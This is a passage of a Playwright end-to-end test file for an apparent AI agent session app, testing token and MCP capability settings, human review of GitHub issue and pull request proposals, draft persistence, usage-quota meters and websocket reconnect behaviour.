  await expect(page.getByText('stop sending it at once, also to sessions that already have them')).toBeVisible();
  await page.getByRole('button', { name: 'Delete', exact: true }).click();
  await expect(tokens.getByTestId('credential')).toHaveCount(0);
  await expect(section.getByTestId('capability')).toContainText('metrics');
  await expect(section.getByTestId('capability')).not.toContainText('Token:');

  await section.getByRole('button', { name: 'Delete metrics' }).click();
  await page.getByRole('button', { name: 'Delete', exact: true }).click();
  await expect(section.getByTestId('capability')).toHaveCount(0);

  // A header name is letters, digits and dashes.
  await tokens.getByRole('button', { name: 'Add token' }).click();
  await tokens.getByLabel('Name', { exact: true }).fill('odd');
  await tokens.getByLabel('Header').fill('X API Key');
  await tokens.getByLabel('Token', { exact: true }).fill('secret');
  await tokens.getByRole('button', { name: 'Save' }).click();
  await expect(tokens.getByText('a header name is letters, digits and dashes')).toBeVisible();
});

test('adds a server the cluster offers as a capability, which follows it and shows when it is unavailable', async ({ page }) => {
  await page.goto('/settings');
  const section = page.getByTestId('capabilities');
  const offered = section.getByTestId('offered-servers');
  const traces = offered.getByTestId('offered-server').filter({ hasText: 'victoriatraces' });
  await expect(traces).toContainText('MCPServer observability/victoriatraces');
  // One with no address yet shows as unavailable.
  await expect(offered.getByTestId('offered-server').filter({ hasText: 'notion' })).toContainText('Unavailable');

  // Adding it takes a name, suggested from the object's, and a description; there's no URL to give.
  await traces.getByRole('button', { name: 'Add victoriatraces' }).click();
  await expect(traces.getByLabel('Name', { exact: true })).toHaveValue('victoriatraces');
  await expect(traces.getByLabel('MCP server URL')).toHaveCount(0);
  await traces.getByLabel('Name', { exact: true }).fill('traces');
  await traces.getByLabel('Description', { exact: true }).fill("Query sessions' traces");
  await traces.getByRole('button', { name: 'Save' }).click();
  const listed = section.getByTestId('capability');
  await expect(listed).toHaveCount(1);
  await expect(listed).toContainText('traces');
  await expect(listed.getByTestId('capability-source')).toContainText('Follows MCPServer observability/victoriatraces');
  await expect(listed).toContainText('mcp-victoriatraces-proxy.observability');
  await expect(listed.getByTestId('capability-unavailable')).toHaveCount(0);
  // Once added, it's no longer offered: it's in the list above.
  await expect(traces).toHaveCount(0);

  // Its description can be edited, its URL can't.
  await listed.getByRole('button', { name: 'Edit traces' }).click();
  await expect(listed.getByLabel('MCP server URL')).toHaveCount(0);
  await listed.getByLabel('Description', { exact: true }).fill('Read the traces of sessions');
  await listed.getByRole('button', { name: 'Save' }).click();
  await expect(listed).toContainText('Read the traces of sessions');

  // While its object isn't ready, it says so.
  const reference = 'toolhive/MCPServer/observability/victoriatraces';
  await page.request.post(`/_mock/offered?reference=${encodeURIComponent(reference)}&available=false`);
  try {
    await page.reload();
    await expect(listed.getByTestId('capability-unavailable')).toBeVisible();
    await expect(listed.getByTestId('capability-source')).toContainText("sessions can't reach it");
  } finally {
    await page.request.post(`/_mock/offered?reference=${encodeURIComponent(reference)}&available=true`);
  }

  await section.getByRole('button', { name: 'Delete traces' }).click();
  await page.getByRole('button', { name: 'Delete', exact: true }).click();
  await expect(section.getByTestId('capability')).toHaveCount(0);
  await expect(offered.getByTestId('offered-server').filter({ hasText: 'victoriatraces' })).toHaveCount(1);
});

test('an offered server that takes a header from a Secret is added with a token for it', async ({ page }) => {
  await page.goto('/settings');
  const tokens = page.getByTestId('credentials-token');
  await tokens.getByRole('button', { name: 'Add token' }).click();
  await tokens.getByLabel('Name', { exact: true }).fill('kubesearch key');
  await tokens.getByLabel('Header').fill('X-API-Key');
  await tokens.getByLabel('Token', { exact: true }).fill('secret');
  await tokens.getByRole('button', { name: 'Save' }).click();
  await expect(tokens.getByTestId('credential')).toContainText('kubesearch key');

  const section = page.getByTestId('capabilities');
  const kubesearch = section.getByTestId('offered-server').filter({ hasText: 'kubesearch' });
  await expect(kubesearch).toContainText('Takes x-api-key');
  await kubesearch.getByRole('button', { name: 'Add kubesearch' }).click();
  await kubesearch.getByLabel('Description', { exact: true }).fill('Search Kubernetes manifests');
  // Without the token, the runtime says what it takes.
  await kubesearch.getByRole('button', { name: 'Save' }).click();
  await expect(kubesearch.getByText('kubesearch takes x-api-key')).toBeVisible();
  await kubesearch.getByRole('combobox', { name: 'Token' }).click();
  await page.getByRole('option', { name: 'kubesearch key' }).click();
  await kubesearch.getByRole('button', { name: 'Save' }).click();
  const listed = section.getByTestId('capability');
  await expect(listed).toContainText('Token: kubesearch key');
  await expect(listed.getByTestId('capability-source')).toContainText('Follows MCPServerEntry toolhive/kubesearch');

  await section.getByRole('button', { name: 'Delete kubesearch' }).click();
  await page.getByRole('button', { name: 'Delete', exact: true }).click();
  await expect(section.getByTestId('capability')).toHaveCount(0);
  await tokens.getByRole('button', { name: 'Delete kubesearch key' }).click();
  await page.getByRole('button', { name: 'Delete', exact: true }).click();
  await expect(tokens.getByTestId('credential')).toHaveCount(0);
});

/** Deletes the user's capabilities, e.g. those granting an offered server added. */
async function deleteCapabilities(page: Page) {
  const listed: { id: string }[] = await (await page.request.get('/api/v1/capabilities')).json();
  for (const definition of listed) await page.request.delete(`/api/v1/capabilities/${definition.id}`);
}

test("an offered server that needs no credential is granted straight away, and added as the user's then", async ({ page }) => {
  try {
    await createSession(page, 'Look at the traces');
    await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
    const grants = page.getByTestId('grants');
    await grants.getByTestId('add-grant').getByRole('combobox', { name: 'Grant' }).click();
    // One that takes a header from a Secret, or isn't available, has to be added in Settings first.
    await expect(page.getByRole('option', { name: /kubesearch/ })).toHaveCount(0);
    await expect(page.getByRole('option', { name: /notion/ })).toHaveCount(0);
    // One named like a built-in is added under another name in Settings first.
    await expect(page.getByRole('option', { name: 'github (offered)' })).toHaveCount(0);
    await page.getByRole('option', { name: 'victoriatraces (offered)' }).click();
    await grants.getByTestId('add-grant').getByRole('button', { name: 'Grant' }).click();
    await expect(grants.getByTestId('grant-victoriatraces')).toContainText('MCPServer observability/victoriatraces');

    await page.goto('/settings');
    const section = page.getByTestId('capabilities');
    const listed = section.getByTestId('capability');
    await expect(listed).toHaveCount(1);
    await expect(listed.getByTestId('capability-source')).toContainText('Follows MCPServer observability/victoriatraces');
    await expect(section.getByTestId('offered-server').filter({ hasText: 'victoriatraces' })).toHaveCount(0);
  } finally {
    await deleteCapabilities(page);
  }
});

test("the card starts a session with an offered server, added as the user's", async ({ page }) => {
  try {
    await openNewSession(page);
    const card = page.getByTestId('starting-card');
    await expect(card.getByTestId('capability-victoriatraces')).toContainText('MCPServer observability/victoriatraces');
    await expect(card.getByTestId('capability-kubesearch')).toHaveCount(0);
    await expect(card.getByTestId('capability-github')).toHaveCount(1);
    await card.getByTestId('capability-victoriatraces').getByRole('checkbox').click();
    await page.getByRole('textbox', { name: 'Prompt' }).fill('Look at the traces');
    await page.getByRole('textbox', { name: 'Prompt' }).press('Enter');
    await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
    await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
    await expect(page.getByTestId('grants').getByTestId('grant-victoriatraces')).toContainText('MCPServer observability/victoriatraces');
    const listed: { name: string; source?: { reference: string } }[] = await (await page.request.get('/api/v1/capabilities')).json();
    expect(listed.map((d) => [d.name, d.source?.reference])).toEqual([['victoriatraces', 'toolhive/MCPServer/observability/victoriatraces']]);
  } finally {
    await deleteCapabilities(page);
  }
});

test('reviews and approves updates to existing issues', async ({ page }) => {
  await createSession(page, 'Tidy the issues in sloppod');
  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'github.issue.update');
  await card.getByRole('button', { name: 'Review' }).click();
  const updates = page.getByTestId('issue-update');
  await expect(updates).toHaveCount(3);
  // Each update names the issue it touches, links to it, and says what it changes (#289).
  const first = updates.nth(0).getByTestId('issue-update-link');
  await expect(first).toHaveText('#100 Reconnect drops the session');
  await expect(first).toHaveAttribute('href', 'https://github.com/bo0tzz/sloppod/issues/100');
  await expect(updates.nth(0).getByTestId('issue-update-changes').getByRole('listitem')).toHaveText([
    'Adds a comment',
    'Removes labels: priority',
    'Closes as completed',
  ]);
  await expect(updates.nth(1).getByTestId('issue-update-link')).toHaveText('#65 Double notices about the same proposal');
  await expect(updates.nth(1)).toContainText('Closes as a duplicate');
  await expect(page.getByTestId('proposal-detail')).toContainText('bo0tzz/sloppod');
  // A rewrite shows against what the issue says now.
  await expect(updates.nth(2).getByTestId('issue-update-title')).toHaveText(
    'Title: Startup failures are only in the logs → Startup failures show in the UI',
  );
  const bodyDiff = updates.nth(2).getByTestId('diff');
  await expect(bodyDiff).toContainText('Body of #59');
  await expect(bodyDiff).toContainText('+1');
  await expect(bodyDiff).toContainText('−1');
  await expect(bodyDiff.getByText('A pod that fails to start says nothing.')).toBeVisible();
  await expect(bodyDiff.getByText('A pod that fails to start says why in the UI.')).toBeVisible();

  // Drop the duplicate close, and reword the first comment.
  await updates.nth(1).getByRole('checkbox', { name: 'Make this update' }).click();
  await page.getByRole('button', { name: 'Edit', exact: true }).click();
  await updates.nth(0).getByRole('textbox', { name: 'Comment' }).fill('Fixed by #148, closing.');
  await page.getByRole('button', { name: 'Update 2 issues' }).click();
  await expect(page.getByTestId('system-notice').last()).toContainText('Your issue updates were approved and made');
  const proposals: { kind: string; payload: { updates: { number: number; comment?: string }[] } }[] = await (
    await page.request.get('/api/v1/proposals')
  ).json();
  const made = proposals.filter((p) => p.kind === 'github.issue.update').at(-1)!;
  expect(made.payload.updates.map((u) => u.number)).toEqual([100, 59]);
  expect(made.payload.updates[0].comment).toBe('Fixed by #148, closing.');
});

test('an issue update reads as what it does, on the card and in the review', async ({ page }) => {
  await createSession(page, 'Tidy one issue in sloppod');
  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'github.issue.update');
  // The card says which issue, and what the update does to it (#289).
  await expect(card.getByTestId('proposal-card-title')).toHaveText('#65 · Adds a comment, Closes as a duplicate');

  await card.getByRole('button', { name: 'Review' }).click();
  const update = page.getByTestId('issue-update');
  await expect(update).toHaveCount(1);
  await expect(page.getByTestId('proposal-detail')).toContainText('bo0tzz/sloppod');
  const link = update.getByTestId('issue-update-link');
  await expect(link).toHaveText('#65 Double notices about the same proposal');
  await expect(link).toHaveAttribute('href', 'https://github.com/bo0tzz/sloppod/issues/65');
  await expect(update.getByTestId('issue-update-changes').getByRole('listitem')).toHaveText([
    'Adds a comment',
    'Closes as a duplicate',
  ]);
});

test('reviews and approves updates to open pull requests', async ({ page }) => {
  await createSession(page, 'Tidy the pull requests in sloppod');
  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'github.pr.update');
  await expect(card).toContainText('Pull request updates');
  await card.getByRole('button', { name: 'Review' }).click();
  const updates = page.getByTestId('issue-update');
  await expect(updates).toHaveCount(2);
  // Named and linked like an issue update, to the pull request's page (#289).
  const first = updates.nth(0).getByTestId('issue-update-link');
  await expect(first).toHaveText('#96 Rework the pod failure messages');
  await expect(first).toHaveAttribute('href', 'https://github.com/bo0tzz/sloppod/pull/96');
  await expect(updates.nth(0)).toContainText('Closes it');
  await expect(updates.nth(0)).not.toContainText('close as');
  await expect(updates.nth(0)).toContainText('Removes labels: wip');
  await expect(updates.nth(1)).toContainText('Marks it ready for review');
  // Named in the order they're carried out: reopening and marking ready come before the text is patched (#289).
  await expect(updates.nth(1).getByTestId('issue-update-changes').getByRole('listitem')).toHaveText([
    'Reopens it',
    'Marks it ready for review',
    'Changes the title',
    'Rewrites the body',
  ]);
  // A rewrite shows against what the pull request says now.
  await expect(updates.nth(1).getByTestId('issue-update-title')).toHaveText('Title: WIP: pod failures → Show why a pod fails to start');
  const bodyDiff = updates.nth(1).getByTestId('diff');
  await expect(bodyDiff).toContainText('Body of #97');
  await expect(bodyDiff.getByText('Closes #59.')).toBeVisible();

  // Leave the close out, and make the other.
  await updates.nth(0).getByRole('checkbox', { name: 'Make this update' }).click();
  await page.getByRole('button', { name: 'Update 1 PR' }).click();
  await expect(page.getByTestId('system-notice').last()).toContainText('Your pull request updates were approved and made');
  const proposals: { kind: string; payload: { updates: { number: number; ready?: boolean }[] } }[] = await (
    await page.request.get('/api/v1/proposals')
  ).json();
  const made = proposals.filter((p) => p.kind === 'github.pr.update').at(-1)!;
  expect(made.payload.updates).toEqual([expect.objectContaining({ number: 97, ready: true })]);
});

test('a pull request whose change moved since it was approved shows what changed, and is set to merge again', async ({ page }) => {
  await createSession(page, 'Merge it again in sloppod');
  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'github.pr.merge');
  await expect(card).toContainText('Merge again');
  await card.getByRole('button', { name: 'Review' }).click();
  const merge = page.getByTestId('merge-proposal');
  await expect(merge.getByRole('link')).toHaveText('#588 Retry with backoff');
  await expect(merge).toContainText('Its change moved since it was approved');
  await expect(merge).not.toContainText('Forgejo merges whatever its head is');
  // The interdiff: the line of the change that was approved, and the one that replaced it.
  const interdiff = page.getByTestId('interdiff');
  await expect(interdiff.getByText('retry_with_backoff();', { exact: false })).toBeVisible();
  await expect(page.getByTestId('changes')).toBeVisible();
  await page.getByRole('button', { name: 'Merge', exact: true }).click();
  await expect(page.getByTestId('system-notice').last()).toContainText('merges once its required checks pass');
});

test('a draft survives a page reload', async ({ page }) => {
  await createSession(page, 'Keep my draft in sloppod');
  await finishTurn(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Half a thought');
  await page.reload();
  await expect(box).toHaveValue('Half a thought');
  await box.fill('');
  await page.reload();
  await expect(box).toHaveValue('');
});

test("a new session's draft is kept while the user looks elsewhere, until it's sent", async ({ page }) => {
  await page.goto('/new');
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Half a new thought');
  await page.goto('/settings');
  await page.getByRole('link', { name: 'New session' }).click();
  await expect(page).toHaveURL(/\/new$/);
  await expect(box).toHaveValue('Half a new thought');

  await box.press('Enter');
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  await page.getByRole('link', { name: 'New session' }).click();
  await expect(page).toHaveURL(/\/new$/);
  await expect(box).toHaveValue('');
});

test('a message a reload cut off is sent once the session loads', async ({ page }) => {
  const id = await createSession(page, 'Send what I left unconfirmed in sloppod');
  await finishTurn(page);
  // As if the page reloaded after sending, before the runtime answered.
  await page.evaluate(
    ([session, messageId]) =>
      localStorage.setItem(
        `sloppod.unconfirmed.${session}`,
        JSON.stringify([{ id: messageId, text: 'Sent just before the reload' }]),
      ),
    [id, crypto.randomUUID()],
  );
  await page.reload();
  await expect(userMessages(page).filter({ hasText: 'Sent just before the reload' })).toHaveCount(1);
  await finishTurn(page);
  // Settled: not sent again after the next reload.
  await page.reload();
  await expect(userMessages(page).filter({ hasText: 'Sent just before the reload' })).toHaveCount(1);
  expect(await page.evaluate((session) => localStorage.getItem(`sloppod.unconfirmed.${session}`), id)).toBeNull();
});

test('a browser whose storage is full still sends', async ({ page }) => {
  await page.addInitScript(() => {
    Storage.prototype.setItem = () => {
      throw new DOMException('full', 'QuotaExceededError');
    };
  });
  await createSession(page, 'Work without storage in sloppod');
  await finishTurn(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Sent anyway');
  await box.press('Enter');
  await expect(userMessages(page).filter({ hasText: 'Sent anyway' })).toHaveCount(1);
  await finishTurn(page);
});

// Two accounts' usage for the mock to report: a Claude one with four windows, its weekly Fable allowance spent, and a ChatGPT one at its limit.
async function mockQuotas(page: Page) {
  const inTwoHours = new Date(Date.now() + 2 * 3600_000).toISOString();
  const quota = (kind: string, name: string, limited: boolean, windows: [string, number, string][]) => ({
    credential_id: `${kind}-${name}`,
    kind,
    name,
    limited,
    resets_at: limited ? inTwoHours : null,
    windows: windows.map(([window, utilization, status]) => ({ window, utilization, resets_at: inTwoHours, status })),
    observed_at: new Date().toISOString(),
  });
  await page.request.post('/_mock/quotas', {
    data: [
      quota('claude', 'work', false, [
        ['seven_day', 0.95, 'warning'],
        ['seven_day_overage_included', 1, 'rejected'],
        ['1_day', 0.4, 'allowed'],
        ['five_hour', 0.2, 'allowed'],
      ]),
      {
        ...quota('chatgpt', 'reviews', true, [['five_hour', 1, 'rejected']]),
        banked_resets: {
          count: 2,
          resets: [
            { id: 'b', kind: 'codex_rate_limits', label: null, count: 1, expires_at: null, clears: null, usable_now: null, use_requires_limit: null },
            {
              id: 'a',
              kind: 'codex_rate_limits',
              label: 'Full reset (Weekly + 5 hr)',
              count: 1,
              expires_at: '2030-01-17T12:00:00Z',
              clears: ['five_hour'],
              usable_now: null,
              use_requires_limit: null,
            },
          ],
          observed_at: new Date().toISOString(),
        },
      },
    ],
  });
}

test('a phone has no sidebar, and the home page shows the usage meters instead', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 844 });
  await mockQuotas(page);
  try {
    await page.goto('/');
    await expect(page.getByTestId('sidebar')).toHaveCount(0);
    const meters = page.getByTestId('quota');
    await expect(meters).toHaveCount(2);
    await expect(meters.filter({ hasText: 'work' }).getByTestId('quota-window')).toHaveCount(4);
    await expect(meters.filter({ hasText: 'reviews' }).getByTestId('quota-limited')).toContainText('Limit reached');
    await expect(meters.first()).toBeInViewport();
    // Nothing runs off the screen's width.
    const overflow = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
    expect(overflow).toBeLessThanOrEqual(0);
  } finally {
    await page.request.post('/_mock/quotas', { data: [] });
  }
});

test('the sidebar shows every usage window of each account, by its name', async ({ page }) => {
  await mockQuotas(page);
  try {
    await page.goto('/settings');
    const meters = page.getByTestId('sidebar').getByTestId('quota');
    await expect(meters).toHaveCount(2);
    // Each account by its name, with every window it reports, shortest first.
    const work = meters.filter({ hasText: 'work' });
    await expect(work).toContainText('Claude');
    const workWindows = work.getByTestId('quota-window');
    await expect(workWindows).toHaveCount(4);
    await expect(workWindows.nth(0)).toHaveAttribute('data-window', 'five_hour');
    await expect(workWindows.nth(0)).toContainText('5-hour');
    await expect(workWindows.nth(0)).toContainText('20%, resets in 2 hours');
    await expect(workWindows.nth(0)).toHaveAttribute('data-level', 'normal');
    await expect(workWindows.nth(1)).toHaveAttribute('data-window', '1_day');
    await expect(workWindows.nth(1)).toContainText('Day');
    await expect(workWindows.nth(2)).toContainText('Week');
    await expect(workWindows.nth(2)).toContainText('95%');
    await expect(workWindows.nth(2)).toHaveAttribute('data-level', 'warning');
    // Fable's own weekly allowance, spent, while the account isn't limited: other models keep working.
    await expect(workWindows.nth(3)).toHaveAttribute('data-window', 'seven_day_overage_included');
    await expect(workWindows.nth(3)).toContainText('Fable week');
    await expect(workWindows.nth(3)).toHaveAttribute('data-level', 'danger');
    await expect(work.getByTestId('quota-limited')).toHaveCount(0);
    const reviews = meters.filter({ hasText: 'reviews' });
    await expect(reviews).toContainText('ChatGPT');
    await expect(reviews.getByTestId('quota-limited')).toContainText('Limit reached, resets in 2 hours');
    await expect(reviews.getByTestId('quota-window')).toHaveAttribute('data-level', 'danger');
    // The resets it holds, with the first to expire.
    await expect(reviews.getByTestId('banked-resets')).toHaveText(/^2 resets · first expires (Jan 17|17 Jan)$/);
    await expect(work.getByTestId('banked-resets')).toHaveCount(0);
  } finally {
    await page.request.post('/_mock/quotas', { data: [] });
  }
});

test('a usage window shows where it is heading at its reset, as the runtime projects it', async ({ page }) => {
  const at = (hours: number) => new Date(Date.now() + hours * 3600_000).toISOString();
  const window = (name: string, utilization: number, projected: number | null, runs_out_at: string | null) => ({
    window: name,
    utilization,
    resets_at: at(50),
    status: 'allowed',
    started_at: at(-118),
    projected,
    runs_out_at,
  });
  const quota = (kind: string, name: string, windows: ReturnType<typeof window>[]) => ({
    credential_id: `${kind}-${name}`,
    kind,
    name,
    limited: false,
    resets_at: null,
    windows,
    observed_at: new Date().toISOString(),
  });
  await page.request.post('/_mock/quotas', {
    data: [
      quota('claude', 'work', [window('seven_day', 0.49, 0.7, null)]),
      quota('chatgpt', 'reviews', [window('seven_day', 0.8, 1.14, at(22)), window('five_hour', 0.1, null, null)]),
    ],
  });
  try {
    await page.goto('/settings');
    const meters = page.getByTestId('sidebar').getByTestId('quota');
    await expect(meters.filter({ hasText: 'work' }).getByTestId('quota-projection')).toHaveText('On course for 70% at the reset');
    // Only the window with a projection says so, running out a day and four hours early.
    const reviews = meters.filter({ hasText: 'reviews' }).getByTestId('quota-projection');
    await expect(reviews).toHaveCount(1);
    await expect(reviews).toHaveText('Runs out ~1 d 4 h before the reset');
  } finally {
    await page.request.post('/_mock/quotas', { data: [] });
  }
});

test.describe('on a Sunday evening in UTC', () => {
  test.use({ timezoneId: 'UTC' });

  test('a window resetting on Tuesday morning resets in 2 days, not tomorrow', async ({ page }) => {
    await page.clock.setFixedTime(new Date('2026-12-06T20:00:00Z'));
    const window = (window: string, resets_at: string) => ({ window, utilization: 0.5, resets_at, status: 'allowed' });
    await page.request.post('/_mock/quotas', {
      data: [
        {
          credential_id: 'claude-work',
          kind: 'claude',
          name: 'work',
          limited: false,
          resets_at: null,
          // 34 hours on, and 27: which round to a day, but one is the day after tomorrow.
          windows: [window('seven_day', '2026-12-08T06:00:00Z'), window('1_day', '2026-12-07T23:00:00Z')],
          observed_at: '2026-12-06T19:59:00Z',
        },
      ],
    });
    try {
      await page.goto('/settings');
      const windows = page.getByTestId('sidebar').getByTestId('quota-window');
      await expect(windows.and(page.locator('[data-window="seven_day"]'))).toContainText('resets in 2 days');
      await expect(windows.and(page.locator('[data-window="1_day"]'))).toContainText('resets tomorrow');
    } finally {
      await page.request.post('/_mock/quotas', { data: [] });
    }
  });
});

/** Has the mock report one Claude account's 5-hour window at `percent`, or no quotas at all. */
const setWorkQuota = (page: Page, percent: number | null) =>
  page.request.post('/_mock/quotas', {
    data:
      percent === null
        ? []
        : [
            {
              credential_id: 'claude-work',
              kind: 'claude',
              name: 'work',
              limited: false,
              resets_at: null,
              windows: [{ window: 'five_hour', utilization: percent / 100, resets_at: null, status: 'allowed' }],
              observed_at: new Date().toISOString(),
            },
          ],
  });

test('the usage meters follow quota changes as they happen, without a reload', async ({ page }) => {
  const set = (percent: number | null) => setWorkQuota(page, percent);
  await set(20);
  try {
    await page.goto('/settings');
    const meter = page.getByTestId('sidebar').getByTestId('quota-window');
    await expect(meter).toContainText('20%');
    await set(30);
    await expect(meter).toContainText('30%');

    // Across switching to a session and on to another.
    await createSession(page, 'Meters while switching sessions');
    await set(40);
    await expect(meter).toContainText('40%');
    await createSession(page, 'Another session for the meters');
    await set(50);
    await expect(meter).toContainText('50%');

    // After the tab was hidden and shown again.
    const visibility = (state: 'hidden' | 'visible') =>
      page.evaluate((state) => {
        Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => state });
        document.dispatchEvent(new Event('visibilitychange'));
      }, state);
    await visibility('hidden');
    await set(60);
    await visibility('visible');
    await expect(meter).toContainText('60%');

    // A change while the connection is down shows once it's back.
    await page.request.post('/_mock/drop?for=1500');
    await set(70);
    await expect(meter).toContainText('70%');

    // An account that's gone takes its meter with it.
    await set(null);
    await expect(page.getByTestId('sidebar').getByTestId('quota')).toHaveCount(0);
  } finally {
    await set(null);
  }
});

test('the page keeps one socket for the list, the meters and the open session, across a reconnect', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const sockets: PageSocket[] = [];
  page.on('websocket', (socket) => sockets.push(socket));
  await setWorkQuota(page, 20);
  try {
    // Its own title each run: a retry, or a repeat, against the same mock finds its own row, not an earlier run's.
    const prompt = `Propose a PR for sloppod, over one socket ${Date.now().toString(36)}`;
    const id = await createSession(page, prompt);
    await finishTurn(page);
    const sidebar = page.getByTestId('sidebar');
    const row = page.getByRole('navigation', { name: 'Sessions' }).getByTestId('session-row').filter({ hasText: prompt });
    await expect(row.getByTestId('phase')).toHaveText('Waiting on you');
    const meter = sidebar.getByTestId('quota-window');
    await expect(meter).toContainText('20%');

    // Moving about the app, a session after another and the settings, opens no other socket.
    await page.getByRole('link', { name: 'New session' }).click();
    // Until the new-session page is up, the session's own composer is the "Prompt" box: typing then would send there.
    await expect(page).toHaveURL(/\/new$/);
    await expect(page.getByTestId('session-title')).toHaveText('New session');
    const box = page.getByRole('textbox', { name: 'Prompt' });
    await box.fill('Say something over the one socket');
    await box.press('Enter');
    await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
    await finishTurn(page);
    await page.getByRole('link', { name: 'Settings', exact: true }).first().click();
    await expect(page).toHaveURL(/\/settings$/);
    await row.click();
    await expect(page).toHaveURL(new RegExp(id));
    expect(sockets).toHaveLength(1);
    expect(sockets[0].isClosed()).toBe(false);

    // Down for a while: what changes meanwhile is read once it's back, with no timer to read it.
    await page.request.post('/_mock/drop?for=1500');
    const proposals: { id: string; status: string }[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
    await page.request.post(`/api/v1/proposals/${proposals.find((p) => p.status === 'pending')!.id}/reject`, { data: {} });
    await setWorkQuota(page, 70);
    await expect(meter).toContainText('70%');
    await expect(row.getByTestId('phase')).toHaveText('Idle');
    // Refused attempts show as sockets too: only one is open.
    const open = () => sockets.filter((socket) => !socket.isClosed());
    expect(open()).toHaveLength(1);

    // And what changes after is pushed on the new socket: the meter, and the session shown.
    await setWorkQuota(page, 80);
    await expect(meter).toContainText('80%');
    const again = page.getByRole('textbox', { name: 'Prompt' });
    await again.fill('Propose a PR for sloppod, once more over the new socket');
    await again.press('Enter');
    await finishTurn(page);
    expect(open()).toHaveLength(1);
  } finally {
    await setWorkQuota(page, null);
  }
});

test('a session opened while a reconnect is still fetching the rest loads once those are through', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const first = 'Say something, the first of two on one socket';
  const second = 'Say something, the second of two on one socket';
  await createSession(page, first);
  await finishTurn(page);
  await createSession(page, second);
  await finishTurn(page);
  const nav = page.getByRole('navigation', { name: 'Sessions' });

  // The reconnect's fetch of the quotas is held, so the connection is still coming up when the other session opens.
  let hold = false;
  let release!: () => void;
  const released = new Promise<void>((resolve) => (release = resolve));
  let fetching!: () => void;
  const started = new Promise<void>((resolve) => (fetching = resolve));
  await page.route('**/api/v1/quotas', async (route) => {
    if (hold) {
      fetching();
      await released;
    }
    await route.fallback();
  });
  hold = true;
  await page.request.post('/_mock/drop');
  await started;
  await nav.getByTestId('session-row').filter({ hasText: first }).click();
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  release();
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await expect(page.getByTestId('reconnecting')).toBeHidden();
});

test('a session left while its load is on its way is closed once the load is through', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const first = 'Say something, left while it reloads';
  const second = 'Say something, opened while it reloads';
  const firstId = await createSession(page, first);
  await finishTurn(page);
  await createSession(page, second);
  await finishTurn(page);
  const nav = page.getByRole('navigation', { name: 'Sessions' });
  await nav.getByTestId('session-row').filter({ hasText: first }).click();
  await expect(page).toHaveURL(new RegExp(firstId));
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible();

  // What the page sends and gets on the sockets from here on.
  const frames: { dir: 'sent' | 'received'; message: { id?: number; method?: string; params?: { sessionId?: string } } }[] = [];
  page.on('websocket', (socket) => {
    socket.on('framesent', ({ payload }) => frames.push({ dir: 'sent', message: JSON.parse(String(payload)) }));
    socket.on('framereceived', ({ payload }) => frames.push({ dir: 'received', message: JSON.parse(String(payload)) }));
  });
  // The socket comes back at once, but the runtime takes 3 s to answer the load; the page moves on meanwhile.
  await page.request.post('/_mock/drop?slowload=3000');
  await expect
    .poll(() => frames.some((frame) => frame.dir === 'sent' && frame.message.method === 'session/load' && frame.message.params?.sessionId === firstId))
    .toBe(true);
  await nav.getByTestId('session-row').filter({ hasText: second }).click();
  await expect(page).not.toHaveURL(new RegExp(firstId));

  // The close goes after the load has been answered, not before, when the runtime wouldn't have the subscription yet.
  await expect.poll(() => frames.some((frame) => frame.dir === 'sent' && frame.message.method === 'session/close')).toBe(true);
  const load = frames.find((frame) => frame.dir === 'sent' && frame.message.method === 'session/load' && frame.message.params?.sessionId === firstId)!;
  const answered = frames.findIndex((frame) => frame.dir === 'received' && frame.message.id === load.message.id && frame.message.method === undefined);
  const closed = frames.findIndex((frame) => frame.dir === 'sent' && frame.message.method === 'session/close' && frame.message.params?.sessionId === firstId);
  expect(answered).toBeGreaterThan(-1);
  expect(closed).toBeGreaterThan(answered);
});

test('a session left and entered again while its load is on its way is loaded once the first is closed', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  // Every load and close the page sends, from the first socket on.
  const sent: { method: string; sessionId: string }[] = [];
  page.on('websocket', (socket) =>
    socket.on('framesent', ({ payload }) => {
      const message = JSON.parse(String(payload));
      if (message.method === 'session/load' || message.method === 'session/close') {
        sent.push({ method: message.method, sessionId: message.params?.sessionId });
      }
    }),
  );
  const first = 'Say something, left and come back to';
  const second = 'Say something, the other one meanwhile';
  const firstId = await createSession(page, first);
  await finishTurn(page);
  await createSession(page, second);
  await finishTurn(page);
  const nav = page.getByRole('navigation', { name: 'Sessions' });
  const row = (prompt: string) => nav.getByTestId('session-row').filter({ hasText: prompt });

  const methods = () => sent.filter((frame) => frame.sessionId === firstId).map((frame) => frame.method);
  // Entering the first session so far: one load, and a close when it was left for the second.
  const before = methods().length;
  // On a connection that's up, the runtime takes 3 s to answer a load: the first session is opened, left and opened
  // again before it has.
  await page.request.post('/_mock/slow-loads?for=3000');
  await row(first).click();
  await expect.poll(() => methods().slice(before)).toEqual(['session/load']);
  await row(second).click();
  await expect(page).not.toHaveURL(new RegExp(firstId));
  await row(first).click();
  await expect(page).toHaveURL(new RegExp(firstId));

  // The second load waits for the first to be answered and closed, or the close would end the one that is shown.
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible();
